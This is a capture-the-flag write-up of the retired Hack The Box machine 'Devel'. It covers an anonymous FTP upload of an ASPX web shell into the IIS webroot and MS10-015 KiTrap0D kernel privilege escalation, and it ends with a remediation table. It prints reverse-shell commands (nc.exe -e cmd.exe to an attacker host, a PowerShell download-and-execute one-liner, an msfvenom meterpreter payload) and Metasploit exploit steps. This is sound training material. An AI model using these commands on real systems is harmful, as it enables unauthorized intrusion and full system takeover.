# Hack The Box — Devel

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows
**Target IP:** 10.10.10.5
**Skills:** Anonymous-FTP-to-webroot file upload RCE (CVE-1999-0497-class misconfiguration), MS10-015 "KiTrap0D" kernel privilege escalation
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Devel is a minimal box built around a single, classic misconfiguration: its FTP service allows anonymous login and writes directly into the IIS webroot, so anything uploaded over FTP becomes immediately executable over HTTP. That gap alone is enough for a full foothold with no further web-layer exploitation needed, and an unpatched kernel takes it the rest of the way to SYSTEM via a well-known local exploit.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 21 | FTP (Microsoft ftpd) |
| 80 | HTTP (Microsoft IIS) |

An FTP service running alongside IIS is itself the thing worth noticing — it isn't a typical pairing for a simple web host, and Nmap's own FTP script confirms anonymous login is permitted, which immediately narrows the likely attack path.

### FTP enumeration
```bash
ftp 10.10.10.5
```
logging in as `anonymous` with any password succeeds. The directory listing shows files that are unmistakably IIS's own default webroot contents — `aspnet_client`, `iisstart.htm`, `welcome.png` — which confirms this isn't an isolated FTP file area but the **same directory IIS serves on port 80**. Visiting port 80 in a browser shows the stock "IIS default page," consistent with that directory having never been customized beyond what's already visible over FTP.

## Initial Access

**Technique: Anonymous-write FTP access to the IIS webroot → arbitrary ASPX file upload → remote code execution**

Because the FTP account can write to the exact directory IIS serves content from, and IIS will execute `.aspx` files as server-side code by default, there's no need for any separate upload-filter bypass or vulnerability in the web application itself — the "vulnerability" is simply that an unauthenticated, write-capable file-transfer service was pointed at a directory the web server treats as executable. Uploading any ASPX web shell is sufficient:
```
ftp> put cmd.aspx
```
```
http://10.10.10.5/cmd.aspx
```
This gives one-shot command execution as the IIS application-pool identity (commonly reported simply as the `web` user in this box's context). From here the notes show three different, functionally equivalent ways of upgrading to an interactive session — useful to document all three since each illustrates a different pivoting technique:

**Option A — Netcat via SMB-hosted binary.** `nc.exe` is shared out using Impacket's `smbserver.py` (after placing it in a local `smb/` directory) and pulled onto the target directly through a UNC path passed to the web shell's command field — avoiding the need for the target to have any outbound HTTP client of its own:
```bash
smbserver.py share smb
nc -nlvp 9001
```
```
\\10.10.14.54\share\nc.exe -e cmd.exe 10.10.14.54 9001
```

**Option B — Nishang PowerShell reverse shell.** `Invoke-PowerShellTcp.ps1` is edited to call back to the listener and hosted over a simple Python web server; the web shell is used to have PowerShell download and execute it in memory — a technique that avoids writing an executable to disk at all:
```
powershell iex(new-object net.webclient).downloadstring('http://10.10.14.14/Invoke-PowerShellTcp.ps1')
```

**Option C — Metasploit meterpreter payload uploaded directly via FTP.** Rather than using the web shell as a stepping stone, an ASPX meterpreter payload is generated and uploaded the same way the original web shell was, then triggered by simply requesting its URL:
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.54 LPORT=4444 -f aspx > rev.aspx
```
```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost tun0
set lport 4444
run
```
```
curl http://10.10.10.5/met_rev_443.aspx
```

Any of the three lands a working shell/session on the box.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: MS10-015 "KiTrap0D" — Windows kernel privilege escalation**

`systeminfo` shows the host has no hotfixes applied, which on an old, deliberately-unpatched training box is effectively an invitation to check for known local kernel exploits rather than anything requiring further enumeration of misconfigurations. With a Meterpreter session already established (via Option C above, or by migrating one of the shell/Nishang sessions into Meterpreter), Metasploit's local exploit suggester is run against the backgrounded session:
```
use post/multi/recon/local_exploit_suggester
set session 1
run
```
Among the results, **MS10-015 (`KiTrap0D`)** stands out as a reliable match. The underlying bug is in how the Windows kernel's `NtVdmControl` call — part of the legacy 16-bit/Virtual DOS Machine (VDM) subsystem carried forward for backward compatibility — validates the segment selectors it's given. A crafted 16-bit instruction can trigger improper handling of this validation, causing the kernel to execute code in ring 0 (kernel mode) on behalf of a ring-3 (user-mode) caller — turning a compatibility feature nobody actively uses anymore into a direct, reliable path from any authenticated local user to full SYSTEM privileges.

```
use exploit/windows/local/ms10_015_kitrap0d
set session 1
set payload windows/meterpreter/reverse_tcp
set lhost tun0
set lport 4444
run
```
This returns a new session running as `NT AUTHORITY\SYSTEM`.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymous-write FTP into the IIS webroot | FTP allowed unauthenticated login and write access to the exact directory IIS executes content from | Disable anonymous FTP; where FTP write access is genuinely needed, it must never point at a web-executable directory — separate file storage from the webroot entirely |
| Arbitrary ASPX file execution | No restriction on executable file types being written to a directory IIS treats as script-executable | Disable execute permissions on any directory accepting untrusted uploads; validate and restrict uploaded file types at the application layer as well |
| Fully unpatched OS (MS10-015) | No hotfixes applied, leaving a well-known public kernel local-privilege-escalation exploit viable | Maintain a regular OS patching cadence; disable legacy subsystems (such as the 16-bit/VDM support MS10-015 targets) where they serve no operational purpose |

## Tools Used
- Nmap
- FTP client
- Impacket `smbserver.py`
- Netcat (`nc.exe`)
- Nishang (`Invoke-PowerShellTcp.ps1`)
- msfvenom / Metasploit Framework (`multi/handler`, `local_exploit_suggester`, `ms10_015_kitrap0d`)
